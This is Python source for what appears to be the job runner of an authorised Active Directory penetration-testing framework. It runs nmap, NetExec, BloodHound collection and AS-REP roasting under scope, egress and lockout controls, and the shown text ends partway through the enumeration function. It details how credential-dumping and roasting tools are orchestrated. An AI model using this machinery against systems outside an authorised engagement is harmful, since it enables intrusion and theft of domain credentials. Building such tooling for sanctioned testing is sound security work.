"""Tool runner: the only component that touches the target network.

It accepts typed job requests only (no shell), checks each one against the
scope policy itself, and runs the tool with a fixed argument list.
"""

from __future__ import annotations

import asyncio
import base64
import contextlib
import hmac
import ipaddress
import json
import os
import re
import secrets
import shutil
import signal
import sys
import tempfile
import time
import uuid
from urllib.parse import quote, urlsplit
from datetime import datetime, timedelta, timezone
from pathlib import Path

import httpx
from fastapi import FastAPI, HTTPException, Request
from fastapi.exceptions import RequestValidationError
from fastapi.responses import JSONResponse, StreamingResponse
from pydantic import BaseModel, ConfigDict, Field

from . import lockout, lockout_read, plugins
from .egress import classify_target_routes, route_problems
from .engagements import resolve_engagement_dir
from .playbooks.acting_plugin import PluginRequest, invocations as plugin_invocations
from .policy.scope import ActionClass, ScopeEngine, Verdict, load_scope
from .settings import Settings
from .pivot_ssh import KeyscanRequest, keyscan_argv, parse_keyscan
from .tools import (
    addcomputer, adaccount, certipy, certlogin, dnsrecords, esc5, gettgt, gpoabuse, cracker, dacl, dcsync, delegation, dpapi, fileread, gpp, kerberoast, ldap_enum, lsass, nmap,
    mssql, netexec, nxc_reads, tickets,
    nopac, pullfile, relay, remote_exec, resolver, responder, secretsdump, sharphound, shadowcred, snaffle, spider, spray,
    ticketer, trust_abuse, web,
    zerologon,
)


def _terminal() -> tuple[dict, list[int]]:
    """A pseudo-terminal for a tool's standard input, and nothing typed into it.

    nmap prints its periodic progress (--stats-every) only when it has a terminal
    (measured 2026-12-07, nmap 7.95: no terminal, no "Timing: About N% done" lines).
    Returns extra arguments for create_subprocess_exec and the descriptors to close
    afterwards. Without pseudo-terminals (Windows, tests) the tool gets no input at
    all and reports less.
    """
    try:
        import fcntl
        import pty
        import termios
    except ImportError:
        return {"stdin": asyncio.subprocess.DEVNULL}, []
    try:
        master, slave = pty.openpty()
    except OSError:
        return {"stdin": asyncio.subprocess.DEVNULL}, []

    def claim() -> None:  # in the child, after it became leader of a new session
        fcntl.ioctl(0, termios.TIOCSCTTY, 0)

    return {"stdin": slave, "start_new_session": True, "preexec_fn": claim}, [master, slave]


async def _capture(*argv: str, timeout: float = 10.0) -> str:
    proc = None
    try:
        proc = await asyncio.create_subprocess_exec(
            *argv,
            stdin=asyncio.subprocess.DEVNULL,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.DEVNULL,
        )
        out, _ = await asyncio.wait_for(proc.communicate(), timeout)
        return out.decode("utf-8", errors="replace")
    except asyncio.TimeoutError:
        if proc is not None:
            kill_process_group(proc)
            if hasattr(proc, "wait"):
                await proc.wait()
        return ""
    except OSError:
        return ""
    except BaseException:
        if proc is not None:
            kill_process_group(proc)
            if hasattr(proc, "wait"):
                await proc.wait()
        raise


def _load(text: str) -> list:
    try:
        return json.loads(text) if text.strip() else []
    except ValueError:
        return []


# Deliberately NOT inherited: proxies, PYTHON*, KRB5CCNAME and anything else ambient. A tool gets
# what is listed here and nothing else, so nothing in the runner's own environment can redirect
# where a tool connects, what it loads, or whose ticket it picks up.
_TOOL_ENV_FIXED = {
    "LANG": "C.UTF-8",               # one encoding, whatever the runner was started with
    "TERM": "dumb",                  # no colour, no cursor codes in what the parsers read
    "NO_COLOR": "1",
    "PYTHONUNBUFFERED": "1",
    "PYTHONDONTWRITEBYTECODE": "1",  # tools never write .pyc into the image's site-packages
}
_DEFAULT_PATH = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
CCACHE_NAME = "krb5ccache"           # <workspace>/krb5ccache: the only place a job's ticket ever lands
_SIGKILL = getattr(signal, "SIGKILL", signal.SIGTERM)  # Windows has no SIGKILL (and no process groups)


def tool_env(workdir: Path, path: str | None = None) -> dict[str, str]:
    """The environment every tool runs under, and the only one.

    Each job owns a workspace, and the tool's HOME, TMPDIR and nxc state all point inside it, so
    whatever a tool writes beside its stdout lands in the workspace and is shredded with it. That is
    not a nicety -- these are the places the tools do write secrets:
      * nxc keeps every credential it recovers in a SQLite workspace database, and appends every
        DPAPI secret to a log file, under its state directory (`NXC_PATH`, default `~/.nxc`);
      * nxc's lsassy module saves the Kerberos tickets it finds, and shadow-creds the PFX it mints,
        under that same directory;
      * the nanodump and procdump modules pull the whole LSASS dump back to the runner
        (`tempfile.gettempdir()` resp. the nxc tmp dir) and never delete that local copy.
    Left shared, those files outlive the job and cross engagements. Here they die with the job.

    KRB5CCNAME is set only when the job materialized a ticket at `CCACHE_NAME`, so a tool's `-k`
    can never pick up a ticket that belongs to another job.
    """
    home, tmp, nxc = workdir / "home", workdir / "tmp", workdir / "nxc"
    for sub in (home, tmp, nxc):
        sub.mkdir(mode=0o700, parents=True, exist_ok=True)
    env = {
        "PATH": path or os.environ.get("PATH") or _DEFAULT_PATH,
        "HOME": str(home),
        "TMPDIR": str(tmp),
        "NXC_PATH": str(nxc),
        **_TOOL_ENV_FIXED,
    }
    if (workdir / CCACHE_NAME).is_file():
        env["KRB5CCNAME"] = str(workdir / CCACHE_NAME)
    return env


# What NetExec prints the first time it uses a state directory (nxc/first_run.py: "Creating
# missing folder ...", "Creating default workspace", "Copying default configuration file";
# nxc/database.py: "[*] Initializing <PROTOCOL> protocol database"). About itself, not the target.
_NXC_SETUP = re.compile(
    r"^\[\*\]\s+(?:Creating (?:missing folder|default workspace)|Initializing \w+ protocol database"
    r"|Copying default configuration file|First time use detected|Creating home directory structure)\b"
)
_ANSI_CODES = re.compile(r"\x1b\[[0-9;]*m")
_TOOL_FAILURE = re.compile(r"^\s*\[-\]\s*(?P<msg>.+?)\s*$", re.M)


def _tool_failure(out: str, starting: str = "") -> str:
    """The last line a tool printed with impacket's failure bullet ("[-] ..."). Its examples and
    certipy both write their errors to STDOUT and exit 0 on them, so a port nothing listens on and
    a domain with nothing to list end the same way. This is what a run quotes when it got nothing
    of its own. `starting` narrows it to lines that begin that way (certipy's "Got error"), for a
    tool that may print a harmless bullet on a clean, empty result."""
    for match in reversed(list(_TOOL_FAILURE.finditer(_ANSI_CODES.sub("", out)))):
        msg = match.group("msg")
        if starting and not msg.startswith(starting):
            continue
        if msg.startswith("Use -debug"):   # certipy's hint under its real error line
            continue
        return msg[:400]
    return ""


def _nxc_mentioned_the_target(out: str) -> bool:
    """Does NetExec's output hold a line that is not one of its first-run setup lines? None when
    it printed nothing at all."""
    lines = [_ANSI_CODES.sub("", line).strip() for line in out.splitlines()]
    return any(line and not _NXC_SETUP.match(line) for line in lines)


EXEC_STDOUT_CAP = 64 * 1024 * 1024
EXEC_STDERR_CAP = 1024 * 1024


async def _stream(proc: asyncio.subprocess.Process, on_line) -> tuple[bytes, bytes]:
    """communicate() that also hands each line of the standard output to `on_line` as it arrives
    (a long run reporting its progress), and still returns both streams capped at the end. A line
    longer than the reader's buffer is skipped, and reading goes on: stopping there would leave
    the pipe undrained and the tool blocked."""
    async def stdout() -> bytes:
        kept = bytearray()
        while True:
            try:
                raw = await proc.stdout.readline()
            except ValueError:
                continue
            if not raw:
                return bytes(kept)
            if len(kept) < EXEC_STDOUT_CAP:
                kept.extend(raw[:EXEC_STDOUT_CAP - len(kept)])
            on_line(raw.decode("utf-8", errors="replace"))

    async def stderr() -> bytes:
        kept = bytearray()
        try:
            await _read_capped(proc.stderr, kept, EXEC_STDERR_CAP)
        except TypeError:
            # Test doubles may expose a zero-arg read() rather than StreamReader.read(n).
            kept.extend((await proc.stderr.read())[:EXEC_STDERR_CAP])
        return bytes(kept)

    out, err, _ = await asyncio.gather(stdout(), stderr(), proc.wait())
    return out, err


async def _communicate_capped(proc: asyncio.subprocess.Process) -> tuple[bytes, bytes]:
    """Drain stdout and stderr of a real subprocess with bounded memory caps."""
    out_kept, err_kept = bytearray(), bytearray()

    async def _drain(stream, kept: bytearray, cap: int) -> None:
        if stream is not None:
            await _read_capped(stream, kept, cap)

    await asyncio.gather(
        _drain(proc.stdout, out_kept, EXEC_STDOUT_CAP),
        _drain(proc.stderr, err_kept, EXEC_STDERR_CAP),
        proc.wait(),
    )
    return bytes(out_kept), bytes(err_kept)


# What the runner keeps of one stream of one plugin run. A plugin is somebody else's program: it
# may print without end, and the rest is read and dropped so that it is never left blocked on a
# full pipe. And how long the runner goes on reading after the plugin has ended: something the
# plugin started may still hold its output open, and the job does not wait for that.
PLUGIN_OUTPUT_CAP = 512 * 1024
PLUGIN_DRAIN_S = 5.0


async def _read_capped(stream, kept: bytearray, cap: int) -> bool:
    """Read a stream to its end into `kept`, keeping at most `cap` bytes. Returns whether more
    came than was kept. `kept` is the caller's, so what was read is there even if this is
    cancelled part-way (a run that timed out still shows what it printed)."""
    cut = False
    while chunk := await stream.read(65536):
        room = cap - len(kept)
        if room > 0:
            kept += chunk[:room]
        cut = cut or len(chunk) > room
    return cut


def kill_process_group(proc: asyncio.subprocess.Process) -> None:
    """Stop a tool and anything it started. Children are started as session leaders, so the whole
    process group goes; where there are no process groups (Windows, tests) the process itself."""
    with contextlib.suppress(ProcessLookupError, PermissionError, OSError):
        pid = getattr(proc, "pid", None)
        if pid is not None and hasattr(os, "killpg"):
            os.killpg(pid, _SIGKILL)
        else:
            proc.kill()


# The jobs that change the directory and revert it inside the job. One that ends without the revert
# having applied has to be heard of even though the job failed: see _supervise.
_CHANGES = ("adwrite", "dacl", "delegation", "shadowcred")

# A crack job has no timeout, so it needs the one thing a timeout gave the others: an end when
# the core that started it stops asking. The core polls about once a second; when nothing has
# asked about the job for this long, the core is gone (restarted, hung) and nothing would store
# what hashcat finds, so the job is stopped rather than left to run for days on its own.
_CRACK_UNWATCHED_S = 300
_CRACK_POLL_S = 3

# A job's files (a kept file, a pulled one) are served from a hold of the job's own: see "a job's
# files" in create_runner_app. One file is sent a mebibyte at a time, and a hold outlives its job
# by this long at most when the core neither seals nor releases it.
FILE_CHUNK = 1024 * 1024
FILE_HOLD_S = 3600
FILE_HOLD_DIR = Path(os.environ.get("TH_FILE_HOLD_DIR") or (Path(tempfile.gettempdir()) / "th-files"))
_JOB_ID = re.compile(r"^[0-9a-f]{12}$")


async def _every(seconds: float, poll) -> None:
    """Call `poll` every `seconds` until the task is cancelled."""
    while True:
        await asyncio.sleep(seconds)
        poll()


async def _supervise(job: dict, workdir: Path, steps, *, result_key: str, initial,
                     procs: dict, ended=None) -> None:
    """Run one job's coroutine and make sure of how the job ends, whatever the coroutine does.

    The guarantees here are structural rather than per-tool, so no tool's own error handling can
    weaken them:
      * the workspace is shredded when the job ends, however it ends;
      * a job that raises, or returns without saying how it went, ends "failed". It is never left
        wedged in "running" (the core would poll it forever);
      * a job that changed the directory and did not get to revert says so in its stderr even when
        the job failed. The core reads the stderr of a failed job; it does not read its result.
    `steps(job, workdir)` is the tool's coroutine. `initial` is the job's empty result.
    `ended(job)`, when given, is told the job has ended, after its workspace is gone: the app
    starts the clock on the job's hold of files there, or drops it at once if the job did not
    end done. It is told whatever else happened here, and nothing it does may fail the job."""
    try:
        await steps(job, workdir)
        if job["status"] == "running":
            job.update(status="failed", stderr=job.get("stderr") or "the job ended without a result")
    except asyncio.CancelledError:
        if job["status"] == "running":
            job["status"] = "cancelled"
        raise
    except Exception as exc:  # a bug in a job fails that job; it never wedges it
        job[result_key] = initial
        job.update(status="failed", stderr=job.get("stderr") or f"job failed: {type(exc).__name__}: {exc}")
    finally:
        left = [job[k] for k in _CHANGES if isinstance(job.get(k), dict) and job[k].get("revert_failed")]
        if left and job["status"] != "done":
            job["stderr"] = (job.get("stderr") or "") + (
                " WARNING: a change made on the target was NOT reverted. Close it by hand: "
                + " | ".join(str(r.get("manual_revert") or "see the plan") for r in left))
        procs.pop(job["id"], None)
        _shred(workdir)
        job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")
        if ended is not None:
            try:
                ended(job)
            except Exception:  # noqa: BLE001 -- a fault in the hold's bookkeeping is not the job's
                pass
        job["_sealed"] = True


def _expire(jobs: dict, seconds: int, held=()) -> None:
    """Forget finished jobs older than `seconds`. A job's result is often made of secrets (a domain's
    NT hashes, recovered passwords), and without this the runner would hold every job of the
    engagement in memory until it restarts. The core polls about once a second and reads a finished
    job within moments of it ending. Running jobs are never touched, and neither is a job whose
    files are still in their hold: the core fetches them by the job's id, so the job is kept until
    the hold goes (`held` holds those ids)."""
    cutoff = datetime.now(timezone.utc) - timedelta(seconds=seconds)
    for job_id, job in list(jobs.items()):
        finished = job.get("finished")
        if job_id in held:
            continue
        if finished and job["status"] != "running" and datetime.fromisoformat(finished) < cutoff:
            del jobs[job_id]


def _zero_files(workdir: Path) -> None:
    """Overwrite every regular file under `workdir` with zeros, in chunks (a dump is large), so that
    deleting them afterwards leaves nothing to recover from underneath."""
    chunk = b"\x00" * (1024 * 1024)
    for path in workdir.rglob("*"):
        if path.is_symlink() or not path.is_file():
            continue  # a link is removed with the directory; its target is someone else's to keep
        with contextlib.suppress(OSError):
            with open(path, "r+b", buffering=0) as handle:
                remaining = path.stat().st_size
                while remaining > 0:
                    written = handle.write(chunk[: min(remaining, len(chunk))])
                    if not written:
                        break
                    remaining -= written
                handle.flush()
                os.fsync(handle.fileno())


def _shred(workdir: Path) -> None:
    """Wipe a workspace so nothing in it can be read back. On tmpfs, removing it is enough. On
    disk every regular file is overwritten first, so an unencrypted private key or an LSASS dump
    cannot be recovered from underneath. Best-effort, and always safe to call, including on a
    directory that is already gone."""
    if not workdir.exists():
        return
    if not str(workdir).startswith("/dev/shm"):
        _zero_files(workdir)
    shutil.rmtree(workdir, ignore_errors=True)


def _not_up(problem: str, pivot_states: dict) -> str:
    """`routed through pivot0 (…), not eth0`, for a pivot the gate says is not carrying traffic,
    becomes a statement about the pivot: the operator reads why, not where."""
    found = re.search(r"^(?P<target>\S+): routed through (?P<dev>pivot\S*) \(", problem)
    if found and pivot_states.get(found.group("dev"), "active") != "active":
        state = str(pivot_states[found.group("dev")]).replace("_", " ")
        return f"{found.group('target')}: routed through {found.group('dev')}, whose tunnel is not up (gate: {state})"
    return problem


def open_governor(settings: Settings) -> lockout.Governor:
    """The lockout governor over the runner's own ledger file. The file is the runner's: the core
    never writes it, and it outlives a restart of either. There is no setting that leaves the
    governor out; a ledger that cannot be opened lets nothing through."""
    directory = Path(os.environ.get("TH_LEDGER_DIR") or (settings.data_dir / "runner-ledger"))
    return lockout.Governor(directory / lockout.LEDGER_NAME)


class LedgerSeed(BaseModel):
    """What the core replays from the evidence log into a ledger that is new: the logins earlier
    jobs sent (job, time, kind, accounts). It can only add to the count."""

    model_config = ConfigDict(extra="forbid")

    records: list[dict] = Field(default_factory=list, max_length=200000)
    complete: bool = False


def create_runner_app(settings: Settings | None = None, gate=None, routes=None) -> FastAPI:
    """gate / routes: async callables that replace the real lookups in tests."""
    settings = settings or Settings.from_env()
    governor = open_governor(settings)
    permits: dict[str, lockout.Decision] = {}   # a running job's leave to log in, by job id
    proofs: dict[str, set[str]] = {}            # account names a running job saw accepted
    waiting: set[str] = set()                   # jobs waiting their turn at a domain

    async def ask_gate() -> dict:
        nothing = {"locked": False, "selected": None, "interface": None}
        if not settings.egress_gate:
            return {**nothing, "problem": "this runner has no egress gate (TH_EGRESS_GATE)"}
        try:
            async with httpx.AsyncClient(timeout=5.0) as client:
                reply = await client.get(f"{settings.egress_gate.rstrip('/')}/status")
                reply.raise_for_status()
                return reply.json()
        except (httpx.HTTPError, ValueError) as exc:
            return {**nothing, "problem": f"egress gate not answering: {exc}"}

    async def read_routes() -> list:
        v4 = [{**r, "family": 4} for r in _load(await _capture("ip", "-j", "route")) if isinstance(r, dict)]
        v6 = [{**r, "family": 6} for r in _load(await _capture("ip", "-j", "-6", "route")) if isinstance(r, dict)]
        return v4 + v6

    gate, routes = gate or ask_gate, routes or read_routes
    app = FastAPI(title="TurboHarness runner", docs_url=None, redoc_url=None)

    @app.exception_handler(RequestValidationError)
    async def refused(request: Request, exc: RequestValidationError) -> JSONResponse:
        """A request a model refused, said without what it held. FastAPI's own answer repeats the
        value of every field it refused, and a refused field can be the login, a hash or a ticket."""
        errors = [
            {"type": error.get("type", ""), "loc": [str(part) for part in error.get("loc", ())], "msg": error.get("msg", "")}
            for error in exc.errors()
        ]
        return JSONResponse(status_code=422, content={"detail": errors})

    jobs: dict[str, dict] = {}
    procs: dict[str, asyncio.subprocess.Process] = {}
    tasks: set[asyncio.Task] = set()
    # Relay sessions are PERSISTENT: a long-lived ntlmrelayx process per session, separate from the
    # one-shot `jobs`. Each record holds the live proc, its ephemeral loot dir, and an in-RAM capped
    # stdout buffer (never persisted, never returned raw — parsed to an outcome, then dropped).
    relays: dict[str, dict] = {}

    # -- a job's files: the hold --------------------------------------------------------------------
    # A job that keeps or pulls files writes them NOT into its workspace, which the supervisor
    # shreds the moment the job ends, but into a hold of its own under FILE_HOLD_DIR. The core
    # takes each file from GET /jobs/{job}/files/{file_id}, seals it into the depot, and says so
    # (POST /jobs/{job}/files/release).
    #
    # WHAT A HOLD IS NOT. It is not a store. A file in it is on the runner's disk IN THE CLEAR
    # from the moment the tool writes it until the core has sealed it: the same as a file in a
    # job's workspace today, and its life is bounded the same way and by the same three events --
    # the release, the hour past the job's end (FILE_HOLD_S), and the runner's start (every
    # directory found there is an orphan then, the job table being empty). A job that does not end
    # done loses its hold at once: a partial file is never loot.
    #
    # `holds` is the runner's own bookkeeping and is never serialized into a job's state: the
    # directory, the files by their ids (path, size, digest), how many streams are reading from it,
    # and its expiry timer.
    holds: dict[str, dict] = {}

    def hold_dir(job_id: str) -> Path:
        """The job's hold, made on first use. A job that holds no file never has one."""
        hold = holds.get(job_id)
        if hold is not None:
            return hold["dir"]
        try:
            FILE_HOLD_DIR.mkdir(parents=True, exist_ok=True)
            directory = FILE_HOLD_DIR / job_id
            directory.mkdir(mode=0o700)
        except OSError as exc:
            raise HTTPException(507, f"could not make the job's hold for its files: {exc}")
        holds[job_id] = {"dir": directory, "files": {}, "reading": 0, "timer": None, "finished": None}
        return directory

    def hold_file(job_id: str, file_id: str, file: Path, size: int, sha256: str) -> None:
        """Say the job holds a file: `file` on the runner's disk (under the hold), its size and its
        SHA-256 as the tool wrote them down. Only what is held this way is ever served."""
        hold = holds.get(job_id)
        if hold is None:
            raise HTTPException(507, "the job has no hold for its files")
        hold["files"][file_id] = {"path": file, "size": size, "sha256": sha256}

    def _shred_behind(directory: Path, reading) -> None:
        """Zero and remove a hold in the background: for a file of gigabytes the zeroing takes
        longer than any caller will wait. A stream still reading from it is never cut: the shred
        starts when the last one has ended."""
        async def when_quiet() -> None:
            while reading():
                await asyncio.sleep(0.25)
            await asyncio.to_thread(_shred, directory)

        task = asyncio.get_running_loop().create_task(when_quiet())
        tasks.add(task)
        task.add_done_callback(tasks.discard)

    def _release(job_id: str) -> int:
        """Strike the job's hold off: no file of it is served again, and it is shredded behind
        this. Returns how many files it held. Saying it of a job that holds nothing is nothing."""
        hold = holds.pop(job_id, None)
        if hold is None:
            return 0
        if hold["timer"] is not None:
            hold["timer"].cancel()
        _shred_behind(hold["dir"], lambda: hold["reading"])
        return len(hold["files"])

    def _job_ended(job: dict) -> None:
        """The supervisor's word that a job has ended: a job that ended done keeps its hold for an
        hour for the core to take its files; any other end loses it now."""
        hold = holds.get(job["id"])
        if hold is None:
            return
        if job["status"] == "done":
            hold["finished"] = time.monotonic()
            hold["timer"] = asyncio.get_running_loop().call_later(FILE_HOLD_S, _release, job["id"])
        else:
            _release(job["id"])

    def _sweep_orphans() -> None:
        """Every directory under FILE_HOLD_DIR that no job holds: at the runner's start that is
        every one of them (the job table is empty), from a life that ended with files unreleased."""
        if not FILE_HOLD_DIR.is_dir():
            return
        for directory in FILE_HOLD_DIR.iterdir():
            if directory.is_dir() and directory.name not in holds:
                _shred_behind(directory, lambda: 0)

    app.router.on_startup.append(_sweep_orphans)

    def _egress_broke(lock: dict, after: dict) -> str | None:
        """After a run, has the locked adapter changed or the lock dropped? If so the run's
        packets may have left by another path and its result must be discarded. Returns the
        reason prefix to put in stderr, or None when the lock held. One copy for every tool."""
        if (
            after.get("problem")
            or not after.get("locked")
            or after.get("interface") != lock.get("interface")
            or after.get("generation") != lock.get("generation")
        ):
            return (
                "egress lock: the selected adapter changed or went away during the run "
                f"({after.get('problem') or 'rules were reinstalled'}). "
            )
        primary = lock.get("interface")
        used_pivots = [i for i in (lock.get("_matched_interfaces") or ()) if i and i != primary]
        if used_pivots:
            live_pivots = {
                p.get("interface") for p in (after.get("pivots") or ()) if p.get("state") == "active"
            }
            missing = [i for i in used_pivots if i not in live_pivots]
            if missing:
                return f"egress lock: pivot {', '.join(missing)} went away during the run. "
        return None

    async def _exec(job: dict, argv: list[str], *, workdir: Path, stdin_text: str | None = None,
                    no_timeout: bool = False, on_line=None, redact: set[str] | None = None) -> str | None:
        """Run one child inside the job's workspace, under the job's proc-tracking and timeout, and
        capture stdout as text. Returns the stdout, or None having set the job failed (could not
        start, or timed out).

        `workdir` is required, and is two things at once: the child's working directory and the
        root of its environment (tool_env). So a tool cannot write outside the workspace that the
        job shreds when it ends -- there is no call to this function that leaves that to the caller.
        Every acting tool shares this; nmap keeps its own streaming reader. stdin_text feeds a
        semi-interactive tool its command on stdin (smbexec has no command positional); it is
        passed verbatim to the process, never through a shell.

        Two more, for the crack job alone. `no_timeout` leaves out the job timeout: a dictionary
        run has none to enforce (hashcat sets no limit either) and ends when the tool does or when
        the operator stops the plan. `on_line` receives each line of stdout as it arrives, to read
        progress off it while the tool runs."""
        try:
            proc = await asyncio.create_subprocess_exec(
                *argv,
                cwd=str(workdir),
                env=tool_env(workdir),
                start_new_session=True,  # a process group of its own: a timeout stops what it started too
                stdin=asyncio.subprocess.PIPE if stdin_text is not None else asyncio.subprocess.DEVNULL,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
        except OSError as exc:
            diagnostic = f"could not start tool: {exc}"
            job.update(status="failed", stderr=_star(diagnostic, redact) if redact else diagnostic)
            return None
        procs[job["id"]] = proc
        if job["status"] == "cancelled":
            # Stopped in the moment between the request and the start. The tool does not start: a
            # job with no timeout would otherwise run on, with nobody left to read what it found.
            kill_process_group(proc)
            await proc.wait()
            return None
        try:
            # Keep the no-stdin path compatible with process doubles that only implement
            # communicate(), while bounding memory on real asyncio subprocess pipes.
            if on_line is not None:
                comm = _stream(proc, on_line)
            elif stdin_text is None and isinstance(proc, asyncio.subprocess.Process):
                comm = _communicate_capped(proc)
            else:
                comm = proc.communicate(stdin_text.encode("utf-8")) if stdin_text is not None else proc.communicate()
            out, err = await asyncio.wait_for(comm, None if no_timeout else settings.job_timeout_s)
        except asyncio.TimeoutError:
            kill_process_group(proc)
            if hasattr(proc, "wait"):
                await proc.wait()
            job.update(status="failed", stderr="timed out")
            return None
        except BaseException:
            kill_process_group(proc)
            if hasattr(proc, "wait"):
                await proc.wait()
            raise
        job["returncode"] = proc.returncode
        # stderr may quote target names, so keep only the tail; it is never a result. (It may also
        # echo a secret; the core stars the revealed secret out of any error text it records.)
        diagnostic = (err or b"").decode("utf-8", errors="replace")
        # Redact before truncating: the boundary may otherwise split a credential.
        job["stderr"] = (_star(diagnostic, redact) if redact else diagnostic)[-4000:]
        return (out or b"").decode("utf-8", errors="replace")

    async def _exec_nxc(job: dict, argv: list[str], *, workdir: Path,
                        stdin_text: str | None = None, redact: set[str] | None = None) -> str | None:
        """_exec for a NetExec run, with one more way to fail.

        When it cannot connect, NetExec exits 0 and says nothing about the target: it reports
        "Failed to create connection object for target ..., exiting..." only with --debug (observed
        on the installed nxc 1.5.1 against a closed port). Read as an empty result, a host that is
        not there came back as a dump or an enumeration that simply found nothing.

        "Says nothing" is not "prints nothing". The first time NetExec uses a state directory it
        prints lines about that directory -- creating folders and a workspace, initializing a
        database per protocol, copying its default configuration (first_run.py, database.py) -- and
        the runner gives it a fresh one for every job. So every job's output opens with about
        twenty lines that are about NetExec itself. What counts is whether anything remains once
        they are taken out: a host that answers always prints something of its own -- its
        description, or the login's success or refusal."""
        out = await _exec(job, argv, workdir=workdir, stdin_text=stdin_text, redact=redact)
        if out is not None and job["id"] in permits:
            # NetExec prints "[+] domain\\account:..." for a login the host accepted. That line is
            # the proof the governor asks for before it stops counting a login.
            # A session the host opened as Guest is not that account's login, and proves nothing.
            proofs.setdefault(job["id"], set()).update(
                found.group(2).lower() for line in out.splitlines() if "(guest)" not in line.lower()
                for found in spray.ACCEPTED_LOGIN.finditer(line))
        if out is not None and len(argv) > 2 and argv[1] == "smb":
            # what NetExec said about the host before it tried anything: kept on the job whatever
            # becomes of the run, for the core to keep on the host's record
            job["host_facts"] = [{**fact, "address": str(argv[2])}
                                 for fact in netexec.parse_smb_host_line(out)]
        if out is not None and _nxc_mentioned_the_target(out) is False and job["status"] != "cancelled":
            job.update(status="failed", stderr=job.get("stderr") or (
                "the host did not answer: NetExec said nothing about the target (it reports an "
                "unreachable one only at debug level, and exits 0)"))
            return None
        return out

    async def run(job: dict, argv: list[str], lock: dict) -> None:
        terminal, descriptors = _terminal()
        try:
            proc = await asyncio.create_subprocess_exec(
                *argv,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
                **terminal,
            )
            procs[job["id"]] = proc
            errors: list[bytes] = []

            async def commentary() -> None:
                # nmap's running commentary: progress for the operator, never the result
                while True:
                    try:
                        raw = await proc.stdout.readline()
                    except ValueError:  # a line longer than the buffer: not progress, skip it
                        continue
                    if not raw:
                        return
                    nmap.read_live(raw.decode("utf-8", errors="replace"), job["live"])

            async def complaints() -> None:
                while chunk := await proc.stderr.read(4096):
                    errors.append(chunk)
                    del errors[:-4]

            try:
                await asyncio.wait_for(asyncio.gather(commentary(), complaints(), proc.wait()), settings.job_timeout_s)
            except asyncio.TimeoutError:
                kill_process_group(proc)
                await proc.wait()
                job.update(status="failed", stderr="timed out")
                return
            job["returncode"] = proc.returncode
            try:  # the result is the XML file, complete or not at all
                job["stdout"] = Path(job["output"]).read_text(encoding="utf-8", errors="replace")
            except OSError:
                job["stdout"] = ""
            job["stderr"] = b"".join(errors).decode("utf-8", errors="replace")[-4000:]
            if job["status"] != "cancelled":
                job["status"] = "done" if proc.returncode == 0 else "failed"
            # If the adapter went away or the rules were reinstalled while the tool ran, some of
            # its packets were dropped. "Nothing answered" would then be a false result.
            after = await gate()
            if job["status"] == "done" and (reason := _egress_broke(lock, after)):
                job.update(status="failed", stdout="", stderr=reason + "Results discarded; run it again.")
        except OSError as exc:
            job.update(status="failed", stderr=f"could not start tool: {exc}")
        finally:
            procs.pop(job["id"], None)
            for descriptor in descriptors:
                with contextlib.suppress(OSError):
                    os.close(descriptor)
            with contextlib.suppress(OSError):
                Path(job["output"]).unlink()
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")
            job["_sealed"] = True

    async def run_collect(job: dict, workdir: Path, req: sharphound.SharphoundRequest, lock: dict) -> None:
        """Run bloodhound-ce-python in a throwaway directory and keep the zip it drops."""
        try:
            # build_argv holds the real secret, for exec only (no shell); _exec stores returncode
            # and the stderr tail on the job (the secret is never in stderr).
            out = await _exec(job, sharphound.build_argv(req), workdir=workdir)
            if out is None:
                return
            zips = sorted(workdir.glob(req.output_glob()))
            if job["returncode"] == 0 and zips:
                job["zip_b64"] = base64.b64encode(zips[-1].read_bytes()).decode("ascii")
                if job["status"] != "cancelled":
                    job["status"] = "done"
            elif job["status"] != "cancelled":
                job.update(status="failed", stderr=job["stderr"] or "the collector produced no zip")
            # If the egress adapter changed or went away during the run, discard: packets may have
            # left by another path, and a half-collection must not be trusted.
            after = await gate()
            if job["status"] == "done" and (reason := _egress_broke(lock, after)):
                job.update(status="failed", zip_b64="", stderr=reason + "Collection discarded; run it again.")
        except Exception as exc:  # never leave a job wedged in "running" on a parse/IO error
            job.update(status="failed", zip_b64="", stderr=job.get("stderr") or f"collection failed: {exc}")
        finally:
            procs.pop(job["id"], None)
            _shred(workdir)
            job["finished"] = datetime.now(timezone.utc).isoformat(timespec="seconds")

    async def run_enum(job: dict, workdir: Path, req: netexec.ReconSpec, lock: dict) -> None:
        """Unauthenticated enumeration + AS-REP roast: build a user list, roast it, keep the
        hashes. No secret goes in (that is the point); the hashes go out to the core, which
        stores them in the depot. Mirrors run_collect's shape (exec, egress-recheck, ingest)
        but with reveal-in absent and the output a user list plus crackable hashes, not a zip."""
        try:
            if req.user_source == netexec.Mode.kerberos:
                # ask the KDC which of the candidate names exist: one AS-REQ each, no password sent
                userfile = workdir / netexec.CANDIDATES_FILE
                userfile.write_text("\n".join(req.candidates), encoding="utf-8")
                asked_text = await _exec(job, netexec.build_kerberos_argv(req, str(userfile)), workdir=workdir)
                if asked_text is None:
                    return
                asked = netexec.parse_kerberos_users(asked_text)
                if asked["error"]:
                    if job["status"] != "cancelled":
                        job.update(status="failed", users=[], hashes=[],
                                   stderr=job.get("stderr") or asked["error"])
                    return
                users = asked["users"]
                job["asked"] = len(req.candidates)
            else:
                users_text = await _exec(job, netexec.build_argv(req, req.user_source), workdir=workdir)
                if users_text is None:
                    return
                users = netexec.parse_users(users_text)
            # what the listing's tool said, for when nothing came of it (never the roast's output)
            job["tool_said"] = netexec.tool_said(asked_text if req.user_source == netexec.Mode.kerberos
                                                 else users_text)
            hashes: list[dict] = []
            if users:
                userfile = workdir / "users.txt"
                userfile.write_text("\n".join(users), encoding="utf-8")
                outfile = workdir / "asrep.txt"
                roast = await _exec(
                    job,
                    netexec.build_argv(req, netexec.Mode.asrep, userfile=str(userfile), outfile=str(outfile)),
                    workdir=workdir,
                )
                if roast is None:
                    return
                if outfile.exists():
                    roast += "\n" + outfile.read_text(encoding="utf-8", errors="replace")
                hashes = netexec.parse_asrep(roast)
            job["users"] = users
            job["hashes"] = hashes
            if job["status"] != "cancelled":
                job["status"] = "done"
            # If the egress adapter changed or went away during the run, discard: the user list
            # and any hashes may have been pulled by another path and must not be trusted.
